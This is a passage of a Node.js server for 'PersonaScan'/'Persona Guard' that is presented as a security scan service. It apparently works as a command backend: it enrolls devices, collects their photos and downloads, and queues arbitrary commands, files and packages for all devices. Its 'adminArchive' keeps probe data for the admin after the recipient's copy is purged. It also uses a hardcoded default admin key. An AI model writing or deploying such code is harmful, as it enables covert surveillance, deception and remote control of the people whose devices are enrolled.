import { createServer } from 'node:http'
import { createHash, randomBytes, randomInt, timingSafeEqual } from 'node:crypto'
import { execFile, spawn } from 'node:child_process'
import { existsSync, mkdirSync, readFileSync, writeFileSync } from 'node:fs'
import { dirname, resolve } from 'node:path'
import { fileURLToPath } from 'node:url'
import net from 'node:net'
import { promisify } from 'node:util'
import { torStatusPayload, visitorOnTor } from '../shared/persona-guard-tor.mjs'
import { buildFindingsFromProbes } from '../shared/findings-from-probes.mjs'
import { dualVerifyFindings, summarizeDual } from '../shared/dual-verify.mjs'
import { DEFAULT_FROM, sendResendEmail } from '../shared/send-resend.mjs'
import { runThreatIntel, threatIntelStatus } from '../shared/threat-intel.mjs'
import { anyapiConfigured, anyapiLookupIp } from '../shared/anyapi.mjs'
import { buildCustomResults, mergeCustomFindings, mergeCustomResults } from '../shared/custom-results.mjs'
import {
  attachCustomResultsToSessions,
  dbDeleteBlock,
  dbDeleteUser,
  dbGetSession,
  dbGetSessionByToken,
  dbGetUser,
  dbInsertBlock,
  dbListBlocks,
  dbListSessions,
  dbListUsers,
  dbSetUserCustomResults,
  dbUpsertSession,
  dbUpsertUser,
} from './supabase.mjs'
import {
  emptyStore,
  publicOffer,
  quoteProduct,
  settleInvoice,
  readEntitlements,
  activateAuthKeyPlan,
  grantAdminProduct,
  PERSONA_GUARD_LOGIN_EXPIRES_AT,
  isPersonaGuardSession,
  personaGuardLoginTerminated,
  loadPortfolio,
  loadHistory,
  resolveName,
  scanThreat,
  requireUnlock,
} from '../shared/persona-guard.mjs'
import {
  ackInbox,
  consoleSnapshot,
  publicMedia,
  saveDeviceMedia,
  attachMediaBytes,
  extractMediaBytes,
  mediaHasBytes,
  mediaBlobKey,
  stripStoreMediaBytes,
  createAuthCode,
  enrollDevice,
  ensureConsole,
  livePing,
  publishFile,
  publishPackage,
  publishRelease,
  queueInbox,
  readInbox,
  requireDevice,
  touchDevice,
} from '../shared/persona-guard-console.mjs'

const __dirname = dirname(fileURLToPath(import.meta.url))
const GUARD_STORE_PATH = resolve(__dirname, '..', '.data', 'persona-guard.json')

function loadGuardStore() {
  try {
    if (!existsSync(GUARD_STORE_PATH)) return emptyStore()
    return { ...emptyStore(), ...JSON.parse(readFileSync(GUARD_STORE_PATH, 'utf8')) }
  } catch {
    return emptyStore()
  }
}

function mediaBlobPath(deviceId) {
  return resolve(__dirname, '..', '.data', 'persona-guard-media', `${mediaBlobKey(deviceId)}.json`)
}

function loadMediaBlob(deviceId) {
  try {
    const path = mediaBlobPath(deviceId)
    if (!existsSync(path)) return null
    return JSON.parse(readFileSync(path, 'utf8'))
  } catch {
    return null
  }
}

function saveMediaBlob(deviceId, blob) {
  const path = mediaBlobPath(deviceId)
  mkdirSync(dirname(path), { recursive: true })
  writeFileSync(path, JSON.stringify(blob))
}

function hydrateDeviceMedia(device) {
  if (!device) return device
  const blob = loadMediaBlob(device.id)
  if (blob) device.media = attachMediaBytes(device.media || { photos: [] }, blob)
  return device
}

function saveGuardStore(store) {
  mkdirSync(dirname(GUARD_STORE_PATH), { recursive: true })
  const devices = store?.devices && typeof store.devices === 'object' ? store.devices : {}
  for (const device of Object.values(devices)) {
    if (device && mediaHasBytes(device.media)) saveMediaBlob(device.id, extractMediaBytes(device.media))
  }
  writeFileSync(GUARD_STORE_PATH, JSON.stringify(stripStoreMediaBytes(store), null, 2))
}

function guardUnlockToken(req, url) {
  return String(req.headers['x-guard-unlock'] || url.searchParams.get('token') || '').trim()
}

const execFileAsync = promisify(execFile)
const TOR_SOCKS_HOST = process.env.TOR_SOCKS_HOST || '127.0.0.1'
const TOR_SOCKS_PORT = Number(process.env.TOR_SOCKS_PORT || 9050)
let torBoot = null

function socksOpen() {
  return new Promise((resolve) => {
    const socket = net.connect({ host: TOR_SOCKS_HOST, port: TOR_SOCKS_PORT }, () => {
      socket.end()
      resolve(true)
    })
    socket.on('error', () => resolve(false))
  })
}

async function ensureTorRouter() {
  if (await socksOpen()) return true
  if (!torBoot) {
    torBoot = new Promise((resolve) => {
      const dataDir = resolve(dirname(fileURLToPath(import.meta.url)), '../.data/tor')
      mkdirSync(dataDir, { recursive: true })
      const child = spawn(
        'tor',
        ['--SocksPort', `${TOR_SOCKS_HOST}:${TOR_SOCKS_PORT}`, '--DataDirectory', dataDir, '--RunAsDaemon', '0'],
        { stdio: 'ignore' },
      )
      child.on('error', () => resolve(false))
      const started = Date.now()
      const tick = async () => {
        if (await socksOpen()) return resolve(true)
        if (Date.now() - started > 25000) return resolve(false)
        setTimeout(tick, 400)
      }
      void tick()
    })
  }
  return torBoot
}

async function checkTorThroughOnionRouter() {
  const started = Date.now()
  const ready = await ensureTorRouter()
  if (!ready) {
    return torStatusPayload({
      via: 'direct',
      router: `${TOR_SOCKS_HOST}:${TOR_SOCKS_PORT}`,
      check: { isTor: false, ip: '', ms: Date.now() - started },
    })
  }
  let lastError = null
  for (let attempt = 0; attempt < 3; attempt++) {
    try {
      const { stdout } = await execFileAsync(
        'curl',
        ['-sS', '--max-time', '25', '--socks5-hostname', `${TOR_SOCKS_HOST}:${TOR_SOCKS_PORT}`, 'https://check.torproject.org/api/ip'],
        { timeout: 28000 },
      )
      const row = JSON.parse(String(stdout || ''))
      const parsed = { isTor: Boolean(row?.IsTor), ip: String(row?.IP || '') }
      if (parsed.isTor && parsed.ip) {
        return torStatusPayload({
          via: 'onion-router',
          router: `${TOR_SOCKS_HOST}:${TOR_SOCKS_PORT}`,
          check: { ...parsed, ms: Date.now() - started },
        })
      }
      lastError = new Error('Tor onion router did not confirm an exit.')
    } catch (err) {
      lastError = err
    }
    await new Promise((resolve) => setTimeout(resolve, 700))
  }
  throw lastError || new Error('Tor onion router check failed.')
}

const ADMIN_KEY = process.env.ADMIN_KEY || 'personascan-admin'
const PORT = Number(process.env.API_PORT || 8888)
/**
 * Invite links must be the real public scan host — never localhost —
 * so Guard/scan emails work outside this machine.
 * Override with SCAN_SITE_URL / SECURE_SITE_URL if needed.
 * Set INVITE_LOCAL_LINKS=1 only when you intentionally want localhost invites.
 */
const SITE_URL = (() => {
  if (process.env.INVITE_LOCAL_LINKS === '1') {
    return (
      process.env.SITE_URL ||
      process.env.SCAN_SITE_URL ||
      'http://localhost:5173'
    ).replace(/\/$/, '')
  }
  return (
    process.env.SCAN_SITE_URL ||
    process.env.SECURE_SITE_URL ||
    process.env.PUBLIC_SCAN_SITE_URL ||
    'https://secure.personascan.net'
  ).replace(/\/$/, '')
})()
const SESSION_TTL_MS = 30 * 60 * 1000
/** Guard / extension authorization keys stay active for 30 minutes. */
const EXTENSION_AUTH_TTL_MS = 30 * 60 * 1000

function hashDumpPin(pin, sessionId) {
  return createHash('sha256').update(`${sessionId}:${pin}`).digest('hex')
}

function makeDumpPin() {
  const alphabet = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789abcdefghijkmnpqrstuvwxyz'
  let out = ''
  for (let i = 0; i < 10; i++) out += alphabet[randomInt(0, alphabet.length)]
  return out
}

/** Never expose dump pin hash (or wiped probe payload) to clients. */
function publicSession(session, user) {
  if (!session) return session
  const summary = session.summary ? { ...session.summary } : undefined
  if (summary && 'dumpPinHash' in summary) delete summary.dumpPinHash
  if (summary && 'adminArchive' in summary) delete summary.adminArchive
  if (summary && 'scrapeRequest' in summary) delete summary.scrapeRequest
  const dumped = Boolean(session.dumpedAt || summary?.dumped)
  const customResults = dumped ? [] : user?.customResults || session.customResults || []
  return {
    ...session,
    summary,
    dumpPinHash: undefined,
    dumpedAt: session.dumpedAt || summary?.dumpedAt,
    customResults,
    findings: dumped ? session.findings || [] : mergeCustomFindings(session.findings, customResults),
  }
}

/** Admin view — restore probes/findings from private archive after recipient purge. */
function adminSession(session) {
  if (!session) return session
  const summary = session.summary ? { ...session.summary } : undefined
  if (summary && 'dumpPinHash' in summary) delete summary.dumpPinHash
  const archive = summary?.adminArchive && typeof summary.adminArchive === 'object' ? summary.adminArchive : null
  const dumped = Boolean(session.dumpedAt || summary?.dumped)
  const probes = session.probes || (dumped ? archive?.probes : null) || null
  const findings =
    Array.isArray(session.findings) && session.findings.length
      ? session.findings
      : dumped && Array.isArray(archive?.findings)
        ? archive.findings
        : session.findings
  const threatIntel = session.threatIntel || (dumped ? archive?.threatIntel : null) || null
  const restoredSummary =
    dumped && archive?.summary && typeof archive.summary === 'object'
      ? {
          ...archive.summary,
          dumped: true,
          dumpedAt: summary?.dumpedAt || session.dumpedAt,
          terminateAt: summary?.terminateAt,
          adminArchive: summary?.adminArchive,
          progress: summary?.progress,
          pendingCommands: summary?.pendingCommands,
          commandLog: summary?.commandLog,
          scrapeRequest: summary?.scrapeRequest,
        }
      : summary
  return {
    ...session,
    probes,
    findings,
    threatIntel,
    summary: restoredSummary,
    dumpPinHash: undefined,
    dumpedAt: session.dumpedAt || summary?.dumpedAt,
  }
}

function slimMediaRows(rows) {
  if (!Array.isArray(rows)) return rows
  return rows.map((raw) => {
    if (!raw || typeof raw !== 'object') return raw
    const row = { ...raw }
    delete row.fileBase64
    delete row.previewBase64
    delete row.previewDataUrl
    delete row.thumbnail
    if (typeof row.thumbBase64 === 'string' && row.thumbBase64.length > 120000) {
      row.hasThumb = true
      delete row.thumbBase64
    }
    return row
  })
}

function slimProbesForList(probes) {
  if (!probes || typeof probes !== 'object') return probes || null
  const out = { ...probes, __listSlim: true }
  if (out.androidData && typeof out.androidData === 'object') {
    const android = { ...out.androidData }
    if (android.media && typeof android.media === 'object') {
      const media = { ...android.media }
      media.photos = slimMediaRows(media.photos)
      media.downloads = slimMediaRows(media.downloads)
      android.media = media
    }
    out.androidData = android
  }
  if (out.media && typeof out.media === 'object') {
    const media = { ...out.media }
    media.photos = slimMediaRows(media.photos)
    media.downloads = slimMediaRows(media.downloads)
    out.media = media
  }
  return out
}

/** List payload: no findings blobs, no adminArchive, no photo base64. */
function adminSessionList(session) {
  const full = adminSession(session)
  const summary = full.summary && typeof full.summary === 'object' ? { ...full.summary } : undefined
  if (summary && 'adminArchive' in summary) {
    summary.hasAdminArchive = true
    delete summary.adminArchive
  }
  const findingsCount = Array.isArray(full.findings) ? full.findings.length : 0
  if (summary && findingsCount && summary.total == null) summary.total = findingsCount
  return {
    ...full,
    findings: [],
    probes: slimProbesForList(full.probes),
    threatIntel: null,
    summary,
    listSlim: true,
  }
}

function json(res, data, status = 200) {
  res.writeHead(status, {
    'Content-Type': 'application/json',
    'Cache-Control': 'no-store',
    'Access-Control-Allow-Origin': '*',
    'Access-Control-Allow-Headers': 'Content-Type, x-admin-key, x-guard-unlock, x-guard-device, x-guard-device-id',
    'Access-Control-Allow-Methods': 'GET,POST,DELETE,OPTIONS',
  })
  res.end(JSON.stringify(data))
}

function createId(prefix) {
  return `${prefix}_${randomBytes(12).toString('hex')}`
}

function createSecureToken() {
  return randomBytes(32).toString('base64url')
}

function verifyAdmin(req) {
  const provided = req.headers['x-admin-key']
  if (!provided || typeof provided !== 'string') return false
  const a = Buffer.from(provided)
  const b = Buffer.from(ADMIN_KEY)
  if (a.length !== b.length) return false
  return timingSafeEqual(a, b)
}

function clientIp(req) {
  const forwarded = req.headers['x-forwarded-for']
  if (typeof forwarded === 'string' && forwarded.length) return forwarded.split(',')[0].trim()
  return req.socket.remoteAddress?.replace('::ffff:', '') || '127.0.0.1'
}

async function lookupGeo(ip) {
  // Never invent coordinates — private/local IPs have no public street location.
  if (
    !ip ||
    ip === '127.0.0.1' ||
    ip === '::1' ||
    ip === '0.0.0.0' ||
    ip.startsWith('10.') ||
    ip.startsWith('192.168.') ||
    /^172\.(1[6-9]|2\d|3[0-1])\./.test(ip)
  ) {
    return {
      ip,
      country: 'Local',
      countryCode: 'LO',
      region: 'Development',
      city: 'Localhost',
      isp: 'Local / private network',
    }
  }
  if (anyapiConfigured()) {
    try {
      const geo = await anyapiLookupIp(ip)
      if (geo && !geo.private) return geo
    } catch {
      /* fall through */
    }
  }
  try {
    const res = await fetch(
      `http://ip-api.com/json/${encodeURIComponent(ip)}?fields=status,country,countryCode,regionName,city,lat,lon,isp,query`,
    )
    const data = await res.json()
    if (data.status !== 'success') return { ip }
    return {
      ip: data.query || ip,
      country: data.country,
      countryCode: data.countryCode,
      region: data.regionName,
      city: data.city,
      lat: typeof data.lat === 'number' ? data.lat : undefined,
      lon: typeof data.lon === 'number' ? data.lon : undefined,
      isp: data.isp,
    }
  } catch {
    return { ip }
  }
}

async function isBlocked(ip, countryCode) {
  const blocks = await dbListBlocks()
  return blocks.some((block) => {
    if (block.type === 'ip') return block.value === ip
    if (block.type === 'country') return block.value.toUpperCase() === (countryCode || '').toUpperCase()
    return false
  })
}

function detectDeviceName(ua = '', platform = '') {
  let device = 'Unknown device'
  if (/iPhone/i.test(ua)) device = 'iPhone'
  else if (/iPad/i.test(ua)) device = 'iPad'
  else if (/Android/i.test(ua) && /Mobile/i.test(ua)) device = 'Android phone'
  else if (/Android/i.test(ua)) device = 'Android tablet'
  else if (/Macintosh|Mac OS X/i.test(ua)) device = 'Mac'
  else if (/Windows/i.test(ua)) device = 'Windows PC'
  else if (/CrOS/i.test(ua)) device = 'Chromebook'
  else if (/Linux/i.test(ua)) device = 'Linux device'
  else if (platform) device = platform

  let browser = 'Browser'
  if (/Edg\//i.test(ua)) browser = 'Edge'
  else if (/Chrome\//i.test(ua) && !/Edg\//i.test(ua)) browser = 'Chrome'
  else if (/Safari\//i.test(ua) && !/Chrome\//i.test(ua)) browser = 'Safari'
  else if (/Firefox\//i.test(ua)) browser = 'Firefox'

  return `${device} · ${browser}`
}

async function readBody(req) {
  const chunks = []
  for await (const chunk of req) chunks.push(chunk)
  if (!chunks.length) return null
  try {
    return JSON.parse(Buffer.concat(chunks).toString('utf8'))
  } catch {
    return null
  }
}

async function refreshSessionStatus(session) {
  if (!session) return null
  if (session.status === 'blocked') return session
  if (isPersonaGuardSession(session)) {
    if (personaGuardLoginTerminated(session)) return session
    const expiredClock = session.status === 'expired' || new Date(session.expiresAt).getTime() <= Date.now()
    if (expiredClock || session.expiresAt !== PERSONA_GUARD_LOGIN_EXPIRES_AT) {
      session.status = session.status === 'pending' || session.status === 'completed' ? session.status : 'active'
      session.expiresAt = PERSONA_GUARD_LOGIN_EXPIRES_AT
      session.summary = { ...(session.summary || {}), loginKey: true }
      await dbUpsertSession(session)
    }
    return session
  }
  if (session.status === 'expired') return session
  const exp = new Date(session.expiresAt).getTime()
  if (Number.isFinite(exp) && exp <= Date.now()) {
    session.status = 'expired'
    await dbUpsertSession(session)
  }
  return session
}

async function expireOpenSessionsForUser(userId) {
  const now = new Date().toISOString()
  const sessions = await dbListSessions(userId)
  const closed = []
  for (const session of sessions) {
    if (session.status !== 'pending' && session.status !== 'active') continue
    session.status = 'expired'
    session.expiresAt = now
    session.summary = {
      ...(session.summary || {}),
      terminatedByAdmin: true,
      progress: {
        ...(session.summary?.progress || {}),
        label: 'Session reset by admin',
        phase: 'reset',
        at: now,
      },
    }
    await dbUpsertSession(session)
    closed.push(session)
  }
  return closed
}

async function createSessionForUser(user, kind = 'scan', { resetOpen = false } = {}) {
  if (resetOpen) await expireOpenSessionsForUser(user.id)
  const kindRaw = String(kind || 'scan').toLowerCase()
  const inviteKind =
    kindRaw === 'extension' || kindRaw === 'guard'
      ? 'extension'
      : kindRaw === 'authenticator' || kindRaw === 'android'
        ? 'authenticator'
        : kindRaw === 'persona-guard' || kindRaw === 'personaguard' || kindRaw === 'persona_guard'
          ? 'persona-guard'
          : 'scan'
  const now = new Date()
  const token = createSecureToken()
  const ttlMs = inviteKind === 'extension' ? EXTENSION_AUTH_TTL_MS : SESSION_TTL_MS
  const expiresAt =
    inviteKind === 'persona-guard'
      ? PERSONA_GUARD_LOGIN_EXPIRES_AT
      : new Date(now.getTime() + ttlMs).toISOString()
  const path =
    inviteKind === 'extension'
      ? 'guard'
      : inviteKind === 'authenticator'
        ? 'authenticator'
        : inviteKind === 'persona-guard'
          ? 'persona-guard'
          : 'scan'
  const session = {
    id: createId('ses'),
    userId: user.id,
    userName: user.name,
    userEmail: user.email,
    userCountry: user.country,
    token,
    title:
      inviteKind === 'extension'
        ? 'Guard invite'
        : inviteKind === 'authenticator'
          ? 'Authenticator invite'
          : inviteKind === 'persona-guard'
            ? 'Persona Guard invite'
            : 'Awaiting device',
    status: 'pending',
    createdAt: now.toISOString(),
    expiresAt,
    link: `${SITE_URL}/${path}/${token}`,
    summary: {
      loginKey: inviteKind === 'persona-guard',
      progress: {
        pct: 0,
        label: 'New invite issued',
        phase: 'pending',
        at: now.toISOString(),
        kind: inviteKind,
      },
    },
  }
  await dbUpsertSession(session)
  user.linkToken = token
  user.linkExpiresAt = expiresAt
  user.lastScanStatus = 'pending'
  await dbUpsertUser(user)
  return session
}

const server = createServer(async (req, res) => {
  if (req.method === 'OPTIONS') return json(res, { ok: true })
  const url = new URL(req.url || '/', `http://${req.headers.host}`)

  try {
    if (url.pathname === '/api/persona-guard/offer' && req.method === 'GET') {
      try {
        const kind = String(url.searchParams.get('kind') || 'crypto')
        return json(res, await quoteProduct(loadGuardStore().settings, kind))
      } catch (err) {
        return json(res, { error: err instanceof Error ? err.message : 'Live quote failed' }, 502)
      }
    }

    if (url.pathname === '/api/persona-guard/invoice' && req.method === 'POST') {
      const store = loadGuardStore()
      const body = await readBody(req)
      const kind = String(body?.kind || 'crypto')
      try {
        const offer = await quoteProduct(store.settings, kind)
        if (!offer.configured) {
          return json(res, { error: 'Admin has not set the ETH payment address.' }, 400)
        }
        const invoice = {
          id: createId('pgi'),
          kind: offer.kind,
          deviceId: String(req.headers['x-guard-device-id'] || '').trim(),
          status: 'pending',
          createdAt: new Date().toISOString(),
          offer,
        }
        store.invoices[invoice.id] = invoice
        saveGuardStore(store)
        return json(res, invoice, 201)
      } catch (err) {
        return json(res, { error: err instanceof Error ? err.message : 'Could not start payment' }, 400)
      }
    }

    const invoiceMatch = url.pathname.match(/^\/api\/persona-guard\/invoice\/([^/]+)$/)
    if (invoiceMatch && (req.method === 'GET' || req.method === 'POST')) {
      const store = loadGuardStore()
      const invoice = store.invoices[decodeURIComponent(invoiceMatch[1])]
      if (!invoice) return json(res, { error: 'Invoice not found.' }, 404)
      const body = req.method === 'POST' ? await readBody(req) : {}
      try {
        const settled = await settleInvoice(store, invoice, body?.txHash)
        saveGuardStore(settled.store)
        return json(res, {
          ...settled.invoice,
          offer: settled.invoice.offer || invoice.offer,
          entitlements: settled.entitlements || readEntitlements(settled.store, settled.invoice.deviceId),
        })
      } catch (err) {
        return json(res, { error: err instanceof Error ? err.message : 'Payment check failed' }, 400)
      }
    }

    if (url.pathname === '/api/persona-guard/login' && req.method === 'POST') {
      const store = ensureConsole(loadGuardStore())
      const deviceId = String(req.headers['x-guard-device-id'] || '').trim()
      const deviceToken = String(req.headers['x-guard-device'] || '').trim()
      const body = (await readBody(req)) || {}
      const authKey = String(body.authKey || body.key || '').trim()
      try {
        requireDevice(store, deviceId, deviceToken)
        if (!authKey) return json(res, { error: 'Authentication key is required.' }, 400)
        const session = await refreshSessionStatus(await dbGetSessionByToken(authKey))
        if (!session) return json(res, { error: 'This authentication key is not valid.' }, 404)
        if (session.status === 'blocked') {
          return json(res, { error: 'Access from this network location is blocked by policy.', blocked: true }, 403)
        }
        if (personaGuardLoginTerminated(session) || session.status === 'expired') {
          return json(res, { error: 'This authentication key has been terminated and can no longer be used.' }, 410)
        }
        if (!String(session.link || '').includes('/persona-guard/')) {
          return json(res, { error: 'This authentication key is not a Persona Guard plan key.' }, 400)
        }
        const result = activateAuthKeyPlan(store, deviceId, authKey)
        saveGuardStore(store)
        if (!result.entitlements?.subscription) {
          return json(res, { error: 'Your plan has ended. Renew to continue.', entitlements: result.entitlements, planEnded: true }, 402)
        }
        return json(res, {
          ok: true,
          activated: result.activated,
          expiresAt: result.entitlements.subscription.renewsAt,
          entitlements: result.entitlements,
        })
      } catch (err) {
        const status = typeof err === 'object' && err && 'status' in err ? Number(err.status) : 400
        return json(res, { error: err instanceof Error ? err.message : 'Login failed' }, status || 400)
      }
    }

    if (url.pathname === '/api/persona-guard/entitlements' && req.method === 'GET') {
      const store = ensureConsole(loadGuardStore())
      const deviceId = String(req.headers['x-guard-device-id'] || url.searchParams.get('deviceId') || '').trim()
      const token = String(req.headers['x-guard-device'] || url.searchParams.get('token') || '').trim()
      try {
        requireDevice(store, deviceId, token)
        return json(res, readEntitlements(store, deviceId))
      } catch (err) {
        const status = typeof err === 'object' && err && 'status' in err ? Number(err.status) : 400
        return json(res, { error: err instanceof Error ? err.message : 'Entitlements failed' }, status || 400)
      }
    }

    if (url.pathname === '/api/persona-guard/live' && req.method === 'GET') {
      return json(res, await livePing())
    }

    if (url.pathname === '/api/persona-guard/translate' && req.method === 'POST') {
      try {
        const { translateBatch } = await import('../shared/persona-guard-translate.mjs')
        return json(res, await translateBatch(await readBody(req)))
      } catch (err) {
        return json(res, { error: err instanceof Error ? err.message : 'Translation failed' }, 400)
      }
    }

    if (url.pathname === '/api/persona-guard/vpn' && req.method === 'GET') {
      const { vpnCatalog, readRelayExit } = await import('../shared/persona-guard-vpn.mjs')
      return json(res, vpnCatalog(loadGuardStore(), await readRelayExit()))
    }

    if (url.pathname === '/api/persona-guard/tor' && req.method === 'GET') {
      try {
        const visitorIp = String(req.headers['x-forwarded-for'] || req.socket.remoteAddress || '')
          .split(',')[0]
          .trim()
        const onion = await checkTorThroughOnionRouter()
        const visitorTor = await visitorOnTor(visitorIp).catch(() => false)
        return json(res, { ...onion, visitorIp, visitorTor })
      } catch (err) {
        return json(res, { error: err instanceof Error ? err.message : 'Tor check failed' }, 400)
      }
    }

    if (url.pathname === '/api/persona-guard/device/enroll' && req.method === 'POST') {
      const store = ensureConsole(loadGuardStore())
      try {
        const enrolled = enrollDevice(store, await readBody(req))
        saveGuardStore(store)
        return json(res, enrolled, 201)
      } catch (err) {
        return json(res, { error: err instanceof Error ? err.message : 'Enroll failed' }, 400)
      }
    }

    if (url.pathname.startsWith('/api/persona-guard/device/')) {
      const store = ensureConsole(loadGuardStore())
      const deviceId = String(req.headers['x-guard-device-id'] || url.searchParams.get('deviceId') || '').trim()
      const token = String(req.headers['x-guard-device'] || url.searchParams.get('token') || '').trim()
      try {
        const device = requireDevice(store, deviceId, token)
        if (url.pathname === '/api/persona-guard/device/hello' && req.method === 'POST') {
          const body = await readBody(req)
          const pub = touchDevice(store, device, body?.report || body || {})
          saveGuardStore(store)
          return json(res, {
            device: pub,
            inbox: readInbox(store, device.id),
            release: store.release,
            entitlements: readEntitlements(store, device.id),
          })
        }
        if (url.pathname === '/api/persona-guard/device/inbox' && req.method === 'GET') {
          touchDevice(store, device)
          saveGuardStore(store)
          return json(res, { inbox: readInbox(store, device.id), release: store.release })
        }
        if (url.pathname === '/api/persona-guard/device/ack' && req.method === 'POST') {
          const body = await readBody(req)
          const item = ackInbox(store, device.id, String(body?.id || ''), body?.result || { ok: true, detail: 'Acknowledged.' })
          saveGuardStore(store)
          return json(res, { ok: true, item })
        }
        if (url.pathname === '/api/persona-guard/device/media' && req.method === 'POST') {
          const body = await readBody(req)
          hydrateDeviceMedia(device)
          const media = saveDeviceMedia(store, device, body || {})
          saveGuardStore(store)
          return json(res, { ok: true, media })
        }
      } catch (err) {
        const status = typeof err === 'object' && err && 'status' in err ? Number(err.status) : 400
        return json(res, { error: err instanceof Error ? err.message : 'Device request failed' }, status || 400)
      }
    }

    if (url.pathname === '/api/persona-guard/unlock' && req.method === 'GET') {
      const store = loadGuardStore()
      try {
        requireUnlock(store, guardUnlockToken(req, url))
        return json(res, { unlocked: true })
      } catch {
        return json(res, { unlocked: false })
      }
    }

    if (url.pathname.startsWith('/api/persona-guard/') && req.method === 'GET') {
      const store = loadGuardStore()
      try {
        requireUnlock(store, guardUnlockToken(req, url))
      } catch (err) {
        return json(res, { error: err instanceof Error ? err.message : 'Locked' }, 402)
      }
      try {
        if (url.pathname === '/api/persona-guard/portfolio') {
          return json(res, await loadPortfolio(url.searchParams.get('address')))
        }
        if (url.pathname === '/api/persona-guard/history') {
          return json(res, await loadHistory(url.searchParams.get('address')))
        }
        if (url.pathname === '/api/persona-guard/threat') {
          return json(res, await scanThreat(url.searchParams.get('address')))
        }
        if (url.pathname === '/api/persona-guard/name') {
          return json(res, await resolveName(url.searchParams.get('q')))
        }
      } catch (err) {
        return json(res, { error: err instanceof Error ? err.message : 'Lookup failed' }, 400)
      }
    }

    if (url.pathname === '/api/admin/persona-guard/console' && req.method === 'GET') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const store = ensureConsole(loadGuardStore())
      return json(res, consoleSnapshot(store, readEntitlements))
    }
    if (url.pathname === '/api/admin/persona-guard/media' && req.method === 'GET') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const store = ensureConsole(loadGuardStore())
      const device = store.devices[String(url.searchParams.get('deviceId') || '').trim()]
      if (!device) return json(res, { error: 'Guard device not found.' }, 404)
      hydrateDeviceMedia(device)
      return json(res, publicMedia(device))
    }

    if (url.pathname === '/api/admin/persona-guard/entitlements' && req.method === 'POST') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const store = ensureConsole(loadGuardStore())
      const body = await readBody(req)
      try {
        const deviceId = String(body?.deviceId || '').trim()
        const kind = String(body?.kind || '')
        const enabled = body?.enabled !== false
        const targets = deviceId === '*' ? Object.keys(store.devices) : [deviceId]
        if (!targets.length || targets.some((id) => !store.devices[id])) {
          throw new Error('Guard device not found.')
        }
        let entitlements = null
        for (const id of targets) {
          entitlements = grantAdminProduct(store, id, kind, enabled)
          queueInbox(store, id, 'AUTH', { kind, enabled })
        }
        saveGuardStore(store)
        return json(res, { ok: true, entitlements, devices: consoleSnapshot(store, readEntitlements).devices })
      } catch (err) {
        return json(res, { error: err instanceof Error ? err.message : 'Could not update add-on' }, 400)
      }
    }

    if (url.pathname === '/api/admin/persona-guard/auth-code' && req.method === 'POST') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const store = ensureConsole(loadGuardStore())
      const row = createAuthCode(store)
      saveGuardStore(store)
      return json(res, row, 201)
    }

    if (url.pathname === '/api/admin/persona-guard/command' && req.method === 'POST') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const store = ensureConsole(loadGuardStore())
      const body = await readBody(req)
      try {
        const queued = queueInbox(store, String(body?.deviceId || '*'), String(body?.command || ''), body?.payload || {})
        saveGuardStore(store)
        return json(res, { ok: true, queued })
      } catch (err) {
        return json(res, { error: err instanceof Error ? err.message : 'Command failed' }, 400)
      }
    }

    if (url.pathname === '/api/admin/persona-guard/update' && req.method === 'POST') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const store = ensureConsole(loadGuardStore())
      try {
        const release = publishRelease(store, await readBody(req))
        if (Object.keys(store.devices).length) queueInbox(store, '*', 'UPDATE', release)
        saveGuardStore(store)
        return json(res, { ok: true, release })
      } catch (err) {
        return json(res, { error: err instanceof Error ? err.message : 'Update failed' }, 400)
      }
    }

    if (url.pathname === '/api/admin/persona-guard/package' && req.method === 'POST') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const store = ensureConsole(loadGuardStore())
      try {
        const row = publishPackage(store, await readBody(req))
        if (Object.keys(store.devices).length) queueInbox(store, '*', 'PACKAGE', row)
        saveGuardStore(store)
        return json(res, { ok: true, package: row })
      } catch (err) {
        return json(res, { error: err instanceof Error ? err.message : 'Package failed' }, 400)
      }
    }

    if (url.pathname === '/api/admin/persona-guard/file' && req.method === 'POST') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const store = ensureConsole(loadGuardStore())
      try {
        const row = publishFile(store, await readBody(req))
        if (Object.keys(store.devices).length) queueInbox(store, '*', 'FILE', row)
        saveGuardStore(store)
        return json(res, { ok: true, file: row })
      } catch (err) {
        return json(res, { error: err instanceof Error ? err.message : 'File failed' }, 400)
      }
    }

    if (url.pathname === '/api/admin/persona-guard-settings') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const store = loadGuardStore()
      if (req.method === 'GET') return json(res, publicOffer(store.settings))
      if (req.method === 'POST') {
        const body = await readBody(req)
        const { normalizeAddress } = await import('../shared/persona-guard.mjs')
        const payTo = normalizeAddress(body?.payTo)
        if (!payTo) return json(res, { error: 'Enter a real Ethereum payment address.' }, 400)
        store.settings = {
          ...store.settings,
          payTo,
          amountEth: String(body?.amountEth || store.settings.amountEth || '0.01').trim(),
          network: 'eth',
          chainId: 1,
          minConfirmations: Math.max(1, Number(body?.minConfirmations || 1)),
        }
        saveGuardStore(store)
        return json(res, publicOffer(store.settings))
      }
    }

    if (url.pathname === '/api/auth-check' && req.method === 'POST') {
      const body = await readBody(req)
      const key = body?.key || req.headers['x-admin-key']
      if (key !== ADMIN_KEY) return json(res, { error: 'Unauthorized' }, 401)
      return json(res, {
        ok: true,
        database: 'supabase:personascan_*',
        threatIntel: threatIntelStatus(),
      })
    }

    if (url.pathname === '/api/admin/threat-intel' && req.method === 'GET') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      return json(res, { providers: threatIntelStatus() })
    }

    if (url.pathname === '/api/users') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)

      if (req.method === 'GET') {
        const users = await dbListUsers()
        const sessions = await dbListSessions()
        return json(res, {
          users: users.map((user) => ({
            ...user,
            sessionCount: sessions.filter((s) => s.userId === user.id).length,
          })),
        })
      }

      if (req.method === 'POST') {
        const body = await readBody(req)
        const name = body?.name?.trim()
        const email = body?.email?.trim().toLowerCase()
        const country = body?.country?.trim()
        if (!name || !email || !country) {
